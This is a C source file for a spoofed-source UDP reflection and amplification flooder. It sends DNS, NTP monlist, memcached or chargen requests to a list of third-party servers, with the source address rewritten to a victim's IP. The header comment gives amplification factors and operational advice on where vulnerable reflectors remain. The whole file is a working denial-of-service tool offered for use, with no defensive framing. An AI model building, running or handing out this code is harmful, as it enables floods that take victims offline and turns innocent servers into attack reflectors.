/*
 * amp.c - UDP reflection/amplification sender (Linux, spoofed source).
 *
 * Build:  gcc -O2 -pthread -o amp amp.c
 * Run:    sudo ./amp <victim-ip> <port> <amplifier-list> <protocol> [threads] [pps]
 *
 *   protocol: dns | ntp | memcached | chargen
 *   amplifier-list: one "ip port" per line (DNS resolver, NTP server, ...)
 *
 * The mechanism, concretely
 * -------------------------
 *   1. We send a small UDP datagram to a third-party service that answers
 *      unauthenticated requests, with the source address rewritten to the
 *      victim.
 *   2. The service sends its (much larger) answer to the victim.
 *   3. Amplification factor = response bytes / request bytes.
 *
 * Payload sizes used here:
 *   dns        ANY query, EDNS0 advertised 4096 -> 60-120x (with DNSSEC zones)
 *   ntp        mode 7 MON_GETLIST (monlist) -> ~200-550x on old ntpd
 *   memcached  "stats\r\n" (UDP)            -> ~10-50x on exposed 11211
 *   chargen    1 byte                       -> huge, but almost extinct
 *
 * Reality check that matters for planning: modern open resolvers are rate
 * limited / BC 38 filtered, monlist was removed in ntpd 4.2.7p26 (2013),
 * memcached UDP is off by default since 1.5.6. The remaining live surface is
 * mostly domestic ISP resolvers and unpatched appliances. Scanners are cheap;
 * use an ensemble, not one protocol.
 *
 * Spoofing requires CAP_NET_RAW (root) and a network whose upstream does not
 * do BCP38 ingress filtering - residential links usually are not filtered
 * outbound at the CPE, which is the entire reason this class still works.
 */

#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <netinet/in.h>
#include <pthread.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <time.h>
#include <unistd.h>

#define MAX_AMP 20000

static volatile int g_stop = 0;
static volatile uint64_t g_sent = 0, g_err = 0;

struct amp {
    struct sockaddr_in sa;
};

static struct amp g_list[MAX_AMP];
static int g_n = 0;
static struct sockaddr_in g_victim;
static int g_proto = 0; /* 0 dns, 1 ntp, 2 memcached, 3 chargen */
static uint32_t g_pps = 50000;

static double now_s(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return ts.tv_sec + ts.tv_nsec / 1e9;
}

/* ---- request builders ---- */

static int build_dns(uint8_t *b, uint64_t r, const char *zone) {
    /* 12-byte header */
    uint16_t id = (uint16_t)(r ^ (r >> 16));
    b[0] = id >> 8; b[1] = id & 0xFF;
    b[2] = 0x01; b[3] = 0x20;          /* RD=1, AD=1 */
    b[4] = 0x00; b[5] = 0x01;          /* QDCOUNT 1 */
    b[6] = b[7] = b[8] = b[9] = 0;
    b[10] = 0x00; b[11] = 0x01;        /* ARCOUNT 1 (EDNS0 -> big answers) */
    size_t p = 12;
    const char *z = zone;
    while (*z) {
        const char *dot = strchr(z, '.');
        size_t l = dot ? (size_t)(dot - z) : strlen(z);
        if (l > 63) l = 63;
        b[p++] = (uint8_t)l;
        memcpy(b + p, z, l);
        p += l;
        if (!dot) break;
        z = dot + 1;
    }
    b[p++] = 0;
    b[p++] = 0x00; b[p++] = 0xFF;      /* QTYPE ANY */
    b[p++] = 0x00; b[p++] = 0x01;      /* QCLASS IN */
    /* OPT record: name=root, type=41, class=4096 (UDP size), ttl=0, rdlen=0 */
    b[p++] = 0x00;
    b[p++] = 0x00; b[p++] = 0x29;
    b[p++] = 0x10; b[p++] = 0x00;
    b[p++] = 0; b[p++] = 0; b[p++] = 0; b[p++] = 0;
    b[p++] = 0x00; b[p++] = 0x00;
    return (int)p;
}

static int build_ntp(uint8_t *b, uint64_t r) {
    memset(b, 0, 48);
    /* mode 7 private, version 2, request MON_GETLIST_1 */
    b[0] = (0 << 6) | (7 << 3) | 2; /* LI=0 VN=2 Mode=7 */
    b[1] = 0;                        /* response bit clear, error clear */
    b[2] = 0; b[3] = 1;              /* implementation id: 1 = UNIX */
    b[4] = 0; b[5] = 3;              /* request code 3 = MON_GETLIST */
    b[8] = (uint8_t)(r >> 56); b[9] = (uint8_t)(r >> 48);
    b[10] = (uint8_t)(r >> 40); b[11] = (uint8_t)(r >> 32);
    return 48;
}

static int build_memcached(uint8_t *b, uint64_t r) {
    memcpy(b, "stats\r\n", 7);
    b[7] = (uint8_t)('0' + (r % 10));
    b[8] = '\r';
    b[9] = '\n';
    return 10;
}

static int build_chargen(uint8_t *b, uint64_t r) {
    (void)r;
    b[0] = 'q';
    return 1;
}

static void *worker(void *v) {
    long tid = (long)v;
    int s = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
    if (s < 0) {
        perror("socket (need root)");
        return NULL;
    }
    int one = 1;
    setsockopt(s, IPPROTO_IP, IP_HDRINCL, &one, sizeof(one));
    int snd = 4 << 20;
    setsockopt(s, SOL_SOCKET, SO_SNDBUF, &snd, sizeof(snd));

    uint64_t rng = (uint64_t)time(NULL) ^ ((uint64_t)getpid() << 16) ^ (uint64_t)(tid * 7919 + 1);
    uint32_t per_thread = g_pps;
    uint32_t burst = per_thread / 20;
    if (burst < 1) burst = 1;
    uint64_t slot_us = (uint64_t)burst * 1000000ULL / per_thread;
    uint8_t pkt[512];

    const char *zones[] = {"isc.org", "com", "net", "isc.sans.edu", "ripe.net"};
    int nz = 5;

    uint64_t local = 0;
    for (;;) {
        if (g_stop) break;
        usleep(slot_us);
        for (uint32_t i = 0; i < burst && !g_stop; i++) {
            /* xorshift */
            uint64_t x = rng;
            x ^= x >> 12; x ^= x << 25; x ^= x >> 27;
            rng = x;
            uint64_t r = x * 0x2545F4914F6CDD1DULL;

            int plen;
            switch (g_proto) {
                case 0: plen = build_dns(pkt, r, zones[r % nz]); break;
                case 1: plen = build_ntp(pkt, r); break;
                case 2: plen = build_memcached(pkt, r); break;
                default: plen = build_chargen(pkt, r); break;
            }

            /* IP header, source = victim (this is the whole trick) */
            uint8_t ip[20];
            memset(ip, 0, 20);
            ip[0] = 0x45;
            uint16_t tot = (uint16_t)(20 + plen);
            ip[2] = tot >> 8; ip[3] = tot & 0xff;
            ip[8] = 64;
            ip[9] = 17;
            memcpy(ip + 12, &g_victim.sin_addr.s_addr, 4);
            /* dst filled below */
            struct amp *a = &g_list[r % (uint64_t)g_n];
            memcpy(ip + 16, &a->sa.sin_addr.s_addr, 4);
            /* IP checksum */
            uint32_t sum = 0;
            for (int k = 0; k < 20; k += 2)
                sum += ((uint32_t)ip[k] << 8) | ip[k + 1];
            while (sum >> 16) sum = (sum & 0xFFFF) + (sum >> 16);
            uint16_t ck = (uint16_t)~sum;
            ip[10] = ck >> 8; ip[11] = ck & 0xff;

            /* UDP header with checksum 0 (legal for IPv4) */
            uint8_t udp[8];
            uint16_t sp = (uint16_t)(1024 + (r >> 24) % 64000);
            udp[0] = sp >> 8; udp[1] = sp & 0xff;
            udp[2] = a->sa.sin_port >> 8; udp[3] = a->sa.sin_port & 0xff;
            uint16_t ul = (uint16_t)(8 + plen);
            udp[4] = ul >> 8; udp[5] = ul & 0xff;
            udp[6] = 0; udp[7] = 0;

            uint8_t out[512];
            memcpy(out, ip, 20);
            memcpy(out + 20, udp, 8);
            memcpy(out + 28, pkt, plen);

            if (sendto(s, out, (size_t)(28 + plen), 0,
                       (struct sockaddr *)&a->sa, sizeof(a->sa)) < 0) {
                __sync_fetch_and_add(&g_err, 1);
            } else if (++local >= 2048) {
                __sync_fetch_and_add(&g_sent, local);
                local = 0;
            }
        }
        __sync_fetch_and_add(&g_sent, local);
        local = 0;
    }
    close(s);
    return NULL;
}

static void on_sig(int sig) { (void)sig; g_stop = 1; }

int main(int argc, char **argv) {
    if (argc < 5) {
        fprintf(stderr,
                "usage: %s <victim-ip> <victim-port> <amplifier-list> "
                "<dns|ntp|memcached|chargen> [threads] [pps]\n", argv[0]);
        return 2;
    }
    memset(&g_victim, 0, sizeof(g_victim));
    g_victim.sin_family = AF_INET;
    if (inet_pton(AF_INET, argv[1], &g_victim.sin_addr) != 1) {
        fprintf(stderr, "bad victim ip\n");
        return 2;
    }
    g_victim.sin_port = htons((uint16_t)atoi(argv[2]));

    if (!strcmp(argv[4], "dns")) g_proto = 0;
    else if (!strcmp(argv[4], "ntp")) g_proto = 1;
    else if (!strcmp(argv[4], "memcached")) g_proto = 2;
    else if (!strcmp(argv[4], "chargen")) g_proto = 3;
    else { fprintf(stderr, "bad protocol\n"); return 2; }

    int threads = argc > 5 ? atoi(argv[5]) : 4;
    g_pps = argc > 6 ? (uint32_t)strtoul(argv[6], NULL, 10) : 20000;

    FILE *f = fopen(argv[3], "r");
    if (!f) { perror("amplifier list"); return 2; }
    char line[256];
    while (fgets(line, sizeof(line), f) && g_n < MAX_AMP) {
        char ip[64];
        int port;
        if (sscanf(line, "%63s %d", ip, &port) != 2) continue;
        struct sockaddr_in sa;
        memset(&sa, 0, sizeof(sa));
        sa.sin_family = AF_INET;
        sa.sin_port = htons((uint16_t)port);
        if (inet_pton(AF_INET, ip, &sa.sin_addr) != 1) continue;
        g_list[g_n++].sa = sa;
    }
    fclose(f);
    if (!g_n) { fprintf(stderr, "no amplifiers parsed\n"); return 2; }

    signal(SIGINT, on_sig);
    signal(SIGTERM, on_sig);
    printf("[*] victim %s:%s amplifiers=%d proto=%s threads=%d pps=%u\n",
           argv[1], argv[2], g_n, argv[4], threads, g_pps);
    printf("[*] ctrl-c to stop\n\n");

    pthread_t th[256];
    if (threads > 256) threads = 256;
    for (long i = 0; i < threads; i++) pthread_create(&th[i], NULL, worker, (void *)i);
    while (!g_stop) {
        sleep(1);
        printf("sent=%llu errors=%llu\n",
               (unsigned long long)g_sent, (unsigned long long)g_err);
    }
    for (int i = 0; i < threads; i++) pthread_join(th[i], NULL);
    printf("[=] total %llu requests\n", (unsigned long long)g_sent);
    return 0;
}
